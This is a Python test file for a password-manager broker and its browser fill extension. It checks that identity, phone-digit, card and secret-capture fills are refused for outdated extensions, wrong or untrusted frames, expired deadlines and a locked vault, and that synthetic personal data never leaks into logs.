    broker.lock()
    assert not broker.extension.restores and not broker.sms.messages


def test_birth_date_pins_seal_only_the_selected_part_for_a_current_paired_extension(capsys, caplog):
    class BirthEntry(Entry):
        birthday = '1987-03-09'

        def get_custom_property(self, key):
            return {IDENTITY_MARKER: 'v1', property_key('bday'): self.birthday}.get(key)

    now, entry = [100.0], BirthEntry(title='Personal')
    broker = make_broker([entry], now=now)
    channel, extension = attach(broker, {5: [Document('TOP', TOP), Document('PAY', HABANERO, 'TOP')]})
    refused = card_failure(kind='identity')
    receipts = []

    def pin(**extra):
        request = dict(action='pin-identity-target', identity_protocol=1, page_id=f'{channel.id}.5',
                       frame_id='TOP', top_url=TOP, selector='#part', field='bday-day', route='extension')
        result = broker.dispatch(request | extra)
        receipts.append(result)
        return result

    def handle():
        result = broker.dispatch(dict(action='search-identities', identity_protocol=1, query='Personal'))
        receipts.append(result)
        return result['entries'][0]['handle']

    def fill(target, selected, **extra):
        request = dict(action='fill-identity', identity_protocol=1, handle=selected,
                       target=target, field='bday-day', start_deadline=now[0] + 4)
        result = broker.dispatch(request | extra)
        receipts.append(result)
        return result

    for channel.version in (None, '0.30.3.15776', '0.31.0', '0.31.0.22672', OTHER_BUILD):
        assert not pin()['ok']
    channel.version = BUILT
    assert pin(phone_digit=1, of_last=4) == pin(field_purpose='bday-month') == refused
    assert pin(frame_id='PAY', frame_url=HABANERO, address_processor=True) == refused
    assert 'pin' not in extension.calls
    assert not pin(frame_id='PAY', frame_url=HABANERO)['ok']
    assert not pin(frame_url=TOP + 'changed')['ok']
    assert not pin(top_url=TOP + 'changed')['ok']
    for extra in (dict(field='bday'), dict(field='bday-month'), dict(format='national'),
                  dict(notify_page=False), dict(identity_protocol=True), dict(start_deadline=now[0])):
        target, selected = pin()['target'], handle()
        assert fill(target, selected, **extra) == refused
        assert not extension.pins and broker._peek(selected) is None
        assert fill(target, handle()) == fill(pin()['target'], selected) == refused
    target = pin()['target']
    now[0] += 30
    assert fill(target, handle()) == refused
    target = pin()['target']
    channel.stale = True
    assert fill(target, handle()) == refused and not pin()['ok']
    channel.stale = False
    for entry.birthday in (None, '', '1987-02-29', '1987-13-02', '9999-01-01', ' 1987-03-09'):
        assert fill(pin(field='bday-year')['target'], handle(), field='bday-year') == refused
    assert 'fill' not in extension.calls and not extension.pins

    entry.birthday = '1987-03-09'
    for field, expected in [('bday-day', '09'), ('bday-month', '03'), ('bday-year', '1987'), ('bday', entry.birthday)]:
        target = pin(field=field, field_purpose=field)['target']
        assert fill(target, handle(), field=field) == dict(ok=True, filled=field, identity_delivery=route.DELIVERY)
        assert extension.filled.pop() == dict(value=expected)
        assert fill(target, handle(), field=field) == refused
        [row] = popup(broker, channel, 'match', kind='identity', **facts())['entries']
        assert not popup(broker, channel, 'release', handle=row['handle'], roles=[field], formats={}, **facts())['ok']
    target, selected = pin()['target'], handle()
    broker.lock()
    assert fill(target, selected)['error'] == 'vault locked'
    assert not extension.pins and not extension.filled
    captured = capsys.readouterr()
    assert entry.birthday not in json.dumps(receipts) + captured.out + captured.err + caplog.text


class SplitPhoneEntry(Entry):
    def get_custom_property(self, key):
        return {IDENTITY_MARKER: 'v1', property_key('tel'): '+1 (555) 010-0128'}.get(key)  # Synthetic only.


def test_tel_national_requires_a_current_extension_and_explicit_format_before_sealing():
    now = [100.0]
    broker = make_broker([SplitPhoneEntry(title='Mobile')], now=now)
    channel, extension = attach(broker, {5: [Document('TOP', TOP), Document('PAY', HABANERO, 'TOP')]})
    national = dict(field='tel-national', format='national', calling_code='1')
    refused = card_failure(kind='identity')

    def pin(**extra):
        request = dict(action='pin-identity-target', identity_protocol=1, page_id=f'{channel.id}.5',
                       frame_id='TOP', top_url=TOP, selector='#phone', field='tel-national', route='extension')
        return broker.dispatch(request | extra)

    def handle():
        return broker.dispatch(dict(action='search-identities', identity_protocol=1, query='Mobile'))['entries'][0]['handle']

    def fill(target, selected, options):
        return broker.dispatch(dict(action='fill-identity', identity_protocol=1, handle=selected,
                                    target=target, start_deadline=now[0] + 4) | options)

    checkout = dict(frame_id='PAY', frame_url=HABANERO, address_processor=True)
    channel.version = '0.30.2.123'
    assert pin() == pin(**checkout) == refused
    channel.version = BUILT
    assert pin(phone_digit=1, of_last=4) == pin(field_purpose='tel') == refused
    assert pin(field_purpose='tel-national', allow_autocomplete_off=True) == refused
    assert 'pin' not in extension.calls
    assert not pin(frame_id='PAY', frame_url=HABANERO)['ok']
    for options in (dict(field='tel-national'), dict(field='tel-national', format='national'),
                    national | dict(format='international'), national | dict(calling_code='44'),
                    national | dict(field='tel'), dict(field='tel'), dict(field='email'),
                    national | dict(start_deadline=now[0]), national | dict(identity_protocol=True)):
        target, selected = pin()['target'], handle()
        assert fill(target, selected, options) == refused
        assert not extension.pins and broker._peek(selected) is None
        assert fill(target, handle(), national) == refused
        assert fill(pin()['target'], selected, national) == refused
    target = pin()['target']
    now[0] += 30
    assert fill(target, handle(), national) == refused
    selected = handle()
    now[0] += 300
    assert fill(pin()['target'], selected, national) == refused
    assert 'fill' not in extension.calls and not extension.pins
    for options in ({}, checkout):
        target = pin(**options)['target']
        assert fill(target, handle(), national) == dict(ok=True, filled='tel-national', identity_delivery=route.DELIVERY)
        assert fill(target, handle(), national) == refused
    assert extension.filled == [dict(value='5550100128')] * 2
    # A popup has no calling code. Even a requested role cannot release the saved phone as tel-national.
    [row] = popup(broker, channel, 'match', kind='identity', **facts())['entries']
    assert not popup(broker, channel, 'release', handle=row['handle'], roles=['tel-national'], formats={}, **facts())['ok']
    target, selected = pin()['target'], handle()
    broker.lock()
    assert fill(target, selected, national)['error'] == 'vault locked'
    assert not extension.pins and len(extension.filled) == 2


def test_a_phone_digit_pin_goes_only_to_an_extension_that_applies_it():
    """Fill extension 0.20.0 and newer pin one box of a split phone-digit challenge; it gets the last digits sealed."""
    broker = make_broker([SplitPhoneEntry(title='Phone (mobile)')])
    channel, extension = attach(broker, {5: [Document('TOP', TOP)]})

    def pin(**extra):
        return broker.dispatch(dict(action='pin-identity-target', identity_protocol=1, page_id=f'{channel.id}.5',
                                    frame_id='TOP', top_url=TOP, selector='#codeEntry-0', field='tel',
                                    route='extension', **extra))
    digit = dict(phone_digit=1, of_last=4)
    reported, channel.version = channel.version, '0.19.0.3'
    assert pin(**digit) == card_failure(kind='identity')
    assert 'pin' not in extension.calls
    channel.version = reported
    for extra in (dict(phone_digit=1), dict(phone_digit=5, of_last=4), dict(phone_digit=1, of_last=4, field_purpose='tel')):
        assert pin(**extra) == card_failure(kind='identity')
    assert 'pin' not in extension.calls
    target = pin(**digit)
    assert target['ok'], target
    assert [p['spec'] for p in extension.pins.values()] == [dict(
        selector='#codeEntry-0', field='tel', phone_digit=1, of_last=4)]
    handle = broker.dispatch(dict(action='search-identities', identity_protocol=1, query='Phone'))['entries'][0]['handle']
    receipt = broker.dispatch(dict(action='fill-identity', identity_protocol=1, handle=handle, target=target['target'],
                                   field='tel', start_deadline=broker.clock() + 4))
    assert receipt == dict(ok=True, filled='tel', identity_delivery=route.DELIVERY)
    # The pinned box's own script picks its digit of these; the whole number never goes to the page.
    assert extension.filled == [dict(value='0128')]


# ----- the one named pin refusal: the page has no focus (fill extension 0.26.0) -----
def test_a_password_or_read_pin_names_only_the_no_focus_refusal():
    broker = make_broker([Entry(username=USERNAME, password=PASSWORD, url=LOGIN), CardEntry()])
    channel, extension = attach(broker, {7: [Document('TOP', LOGIN)], 5: [Document('TOP', TOP)]})
    extension.pin_reason = 'no-focus'
    for mode in ('password', 'username', 'totp'):
        assert pin_password(broker, channel, 7, 'TOP', LOGIN, mode=mode) == focus_failure()
    assert pin_password(broker, channel, 7, 'TOP', LOGIN, mode='login', username_selector='#username') == focus_failure()
    assert read_pin(broker, channel, 7, 'TOP', LOGIN) == focus_failure()
    assert read_pin(broker, channel, 7, 'TOP', LOGIN, read_kind='qr') == focus_failure()
    assert 'focus' in focus_failure()['error'] and focus_failure()['delivery'] == 'not-started'
    # A card pin never takes it: only password and read pins name a reason.
    assert card_pin(broker, channel, 'TOP') == card_failure()
    # Every other refusal stays generic, also a reason the broker does not know.
    for reason in ('tab-url', 'document', 'busy', 'no-focus-x', 'selector'):
        extension.pin_reason = reason
        assert pin_password(broker, channel, 7, 'TOP', LOGIN) == failure(), reason
        assert read_pin(broker, channel, 7, 'TOP', LOGIN) == failure(), reason
    extension.pin_reason = None
    assert pin_password(broker, channel, 7, 'TOP', LOGIN, selector='#missing') == failure()
    assert pin_password(broker, channel, 7, 'TOP', LOGIN)['ok']


@pytest.mark.parametrize('kind', ['card', 'identity', 'code'])
def test_a_card_identity_or_code_pin_refusal_names_the_extensions_check(kind):
    """Fill extension 0.29.0 names the first failed check of a refused card, identity or code pin with the
    CDP route's code; the broker passes on only a code of that table, and only for these kinds."""
    broker = make_broker([CardEntry(), IdentityEntry(title='Home')])
    channel, extension = attach(broker, {5: [Document('TOP', TOP)]})

    def pin():
        if kind == 'code':
            return code_pin(broker, channel)
        if kind == 'card':
            return card_pin(broker, channel, 'TOP')
        return broker.dispatch(dict(action='pin-identity-target', identity_protocol=1, page_id=f'{channel.id}.5',
                                    frame_id='TOP', top_url=TOP, selector='#given', field='given-name',
                                    route='extension'))
    extension.pin_reason = 'field-hidden'
    assert pin() == refusal('field-hidden', f'{kind} fill')
    for other in ('no-such-check', 'tab-url', 'field hidden', 7):
        extension.pin_reason = other
        assert pin() == card_failure(kind=kind)
    assert not broker.extension.pins
    # A password pin keeps its own refusals: a code of this table from the extension is not one of them.
    extension.pin_reason = 'field-hidden'
    assert pin_password(broker, channel, 5, 'TOP', TOP) == failure()


def test_checkout_address_opt_in_binds_processor_and_rechecks_approval(monkeypatch):
    broker = make_broker([IdentityEntry(title='Home')])
    custom = 'https://hosted.example.net'
    tabs = {5: [Document('TOP', TOP), Document('PAY', HABANERO, 'TOP'),
                Document('SIBLING', 'https://pay.example.com/form', 'TOP'),
                Document('CUSTOM', custom + '/address', 'TOP'),
                Document('NESTED', HABANERO, 'CUSTOM'), Document('BELOW', HABANERO, 'SIBLING')]}
    channel, extension = attach(broker, tabs)

    def pin(frame, **options):
        request = dict(action='pin-identity-target', identity_protocol=1, page_id=f'{channel.id}.5',
                       frame_id=frame, top_url=TOP, selector='#given', field='given-name', route='extension')
        return broker.dispatch(request | options)

    def fill(target):
        handle = broker.dispatch(dict(action='search-identities', identity_protocol=1, query='Home'))['entries'][0]['handle']
        return broker.dispatch(dict(action='fill-identity', identity_protocol=1, handle=handle, target=target['target'],
                                    field='given-name', start_deadline=broker.clock() + 4))

    assert not pin('PAY', frame_url=HABANERO)['ok']
    assert not pin('PAY', address_processor=True)['ok']
    for frame in ('SIBLING', 'CUSTOM', 'NESTED', 'TOP'):
        assert not pin(frame, address_processor=True, frame_url=extension.chain(5, frame)[-1]['url'])['ok']
    assert not pin('PAY', address_processor=True, frame_url=HABANERO, field='tel', phone_digit=1, of_last=4)['ok']
    assert fill(pin('PAY', address_processor=True, frame_url=HABANERO))['ok']
    # A frame of the merchant's site may stand between the top page and the processor frame.
    assert fill(pin('BELOW', address_processor=True, frame_url=HABANERO))['ok'] and extension.filled.pop()
    assert not pin('BELOW', frame_url=HABANERO)['ok']
    # An owner that the probe bound: an iframe src on the frame's site keeps the pin, another site refuses.
    extension.owner_origin = 'https://m.stripe.com'
    assert fill(pin('PAY', address_processor=True, frame_url=HABANERO))['ok']
    extension.owner_origin = 'https://evil.example.net'
    assert pin('PAY', address_processor=True, frame_url=HABANERO) == refusal('frame-owner', 'identity fill')
    assert not broker.extension.pins and not extension.pins
    extension.owner_origin = None
    approved = [custom]
    monkeypatch.setattr(broker.extension, '_approved_processors', lambda: approved)
    target = pin('CUSTOM', address_processor=True, frame_url=custom + '/address')
    assert target['ok']
    approved.clear()
    assert not fill(target)['ok']
    assert extension.filled == [dict(value='Synthetic')] * 2


def test_only_discovered_checkout_frames_accept_a_digest(monkeypatch):
    broker = make_broker([CardEntry()])
    origin = 'https://js.stripe.com'
    channel, extension = attach(broker, {5: [Document('TOP', TOP), Document('CARD', origin, 'TOP')]})
    leaf = dict(document_id='CARD', url=origin, url_sha256='a' * 64)
    chain = [dict(document_id='TOP', url=TOP), leaf]
    monkeypatch.setattr(extension, 'chain', lambda tab, document: chain)
    # FakeExtension checks that the broker seals the complete chain, including the digest.
    fills_card_number(broker, channel, 'CARD')
    assert not card_pin(broker, channel, 'CARD', frame_url=origin)['ok']
    with pytest.raises(route.ExtensionError):
        route._facts(dict(tab_id=5, document_id='CARD', top_url=TOP, chain=chain))
    for bad in (dict(url_sha256='wrong'), dict(url=origin + '/path'), dict(url='http://example.com')):
        chain[-1] = leaf | bad
        assert not card_pin(broker, channel, 'CARD')['ok']


@pytest.mark.parametrize('version,address,asks', [
    ('0.32.4', True, False), ('0.32.4', False, True), ('0.32.5', True, True), ('0.32.3', False, False)])
def test_namecheap_ip_check_needs_the_overlay_support(monkeypatch, version, address, asks):
    from akdbx import namecheap
    broker = make_broker()
    channel, extension = attach(broker, {4: [Document('TOP', namecheap.DASHBOARD)]})
    calls = []
    monkeypatch.setattr(channel, 'supports', lambda needs: version_tuple(version) >= needs)
    monkeypatch.setattr(channel, 'seal', lambda *a: 'sealed')
    monkeypatch.setattr(channel, 'checked_call', lambda op, *a, **k: calls.append(op) or {})
    monkeypatch.setattr(channel, 'open', lambda *a: None)
    request = dict(page_id=channel.id + '.4', frame_id='A' * 32, top_url=namecheap.DASHBOARD)
    with pytest.raises(route.ExtensionError):
        broker.extension.namecheap_controls(dict(request, client_ip='192.0.2.1') if address else request)
    assert calls == ['namecheap-page'] * asks


def test_namecheap_field_name_still_allows_ordinary_capture_and_replacement(capture_broker):
    from akdbx import namecheap
    broker = capture_broker
    channel, extension = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    extension.secret = SECRET
    pin = read_pin(broker, channel, 4, 'TOP', SECRET_SITE)
    receipt = capture(broker, pin['target'], field=namecheap.FIELD)
    assert receipt['ok']
    handle = broker.dispatch(dict(action='search', query='Synthetic API'))['entries'][0]['handle']
    extension.secret = SECRET + 'new'
    pin = read_pin(broker, channel, 4, 'TOP', SECRET_SITE)
    result = broker.dispatch(dict(action='capture-secret', capture_protocol=1, target=pin['target'],
                                  field=namecheap.FIELD, handle=handle, replace=True, metadata=receipt['metadata']))
    assert result['ok']
    entry = broker.vault.entries[0]
    assert entry.get_custom_property(namecheap.FIELD) == SECRET + 'new'
    assert entry.get_custom_property(namecheap.OWNER) is None
